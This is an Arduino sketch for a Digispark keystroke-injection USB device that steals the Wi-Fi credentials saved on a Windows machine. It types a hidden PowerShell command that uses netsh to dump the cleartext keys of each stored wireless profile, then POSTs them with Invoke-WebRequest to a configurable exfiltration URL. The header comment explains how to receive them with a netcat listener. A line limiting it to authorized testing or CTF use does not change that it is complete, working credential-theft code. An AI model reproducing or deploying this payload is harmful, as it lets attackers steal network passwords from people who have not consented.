/*
 * wifi_stealer.ino — exfil saved Wi-Fi credentials via HTTP POST
 *
 * Config: set EXFIL_URL below.
 *
 * Chain:
 *   1. Win+R → hidden PS
 *   2. Enumerate saved WLAN profiles with netsh
 *   3. Extract key/pass for each profile
 *   4. POST collected blob to EXFIL_URL
 *
 * Receive with:  nc -lvnp 8080   or any HTTP listener that logs bodies.
 * The body is plain text: "SSID: <name>  PASS: <key>" per line.
 *
 * Board: Digispark (Default - 16.5mhz)   Library: DigiKeyboard.h
 * FOR AUTHORIZED TESTING AND CTF ENVIRONMENTS ONLY.
 */

#include "DigiKeyboard.h"
#include "common.h"

#define EXFIL_URL  "http://192.168.1.1:8080/collect"

void setup(void) { pinMode(LED, OUTPUT); DigiKeyboard.sendKeyStroke(0); }

void loop(void) {
    blink(2, 300);
    DigiKeyboard.sendKeyStroke(0);
    DigiKeyboard.sendKeyStroke(KEY_R, MOD_GUI_LEFT);
    DigiKeyboard.delay(800);

    DigiKeyboard.print("powershell -WindowStyle Hidden -NonInteractive -Command \"");

    /* Build credential list: enumerate profiles, extract keys, assemble string */
    DigiKeyboard.print(
        "$r=(netsh wlan show profiles|Select-String 'All User Profile');"
        "$b=($r|ForEach-Object{"
            "$n=($_ -replace'.*:\\s*','').Trim();"
            "$p=(netsh wlan show profile name=$n key=clear|"
                "Select-String 'Key Content').ToString() -replace'.*:\\s*',''|"
                "ForEach-Object{$_.Trim()};"
            "\\\"$n : $p\\\""
        "})-join'|';"
        "Invoke-WebRequest -Uri '" EXFIL_URL "'"
        " -Method POST -Body $b -UseBasicParsing -TimeoutSec 10 2>$null\""
    );

    DigiKeyboard.sendKeyStroke(KEY_ENTER);
    DigiKeyboard.delay(5000);

    blink(3, 150);
    for (;;) {}
}
